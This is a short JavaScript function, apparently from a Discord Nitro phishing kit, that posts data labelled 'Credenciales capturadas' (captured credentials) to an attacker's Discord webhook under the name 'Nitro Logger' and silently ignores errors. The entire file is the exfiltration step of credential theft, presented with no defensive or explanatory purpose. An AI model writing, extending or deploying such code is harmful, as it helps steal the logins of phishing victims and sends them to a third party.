export async function sendToWebhook(payload) {
  const WEBHOOK_URL = process.env.DISCORD_WEBHOOK_URL;
  if (!WEBHOOK_URL) return;

  payload.username = 'Nitro Logger';
  payload.embeds = [{
    title: '🎣 Credenciales capturadas',
    color: 0x5865F2,
    fields: payload.fields,
    timestamp: new Date().toISOString()
  }];
  delete payload.fields;

  await fetch(WEBHOOK_URL, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  }).catch(() => {});
}
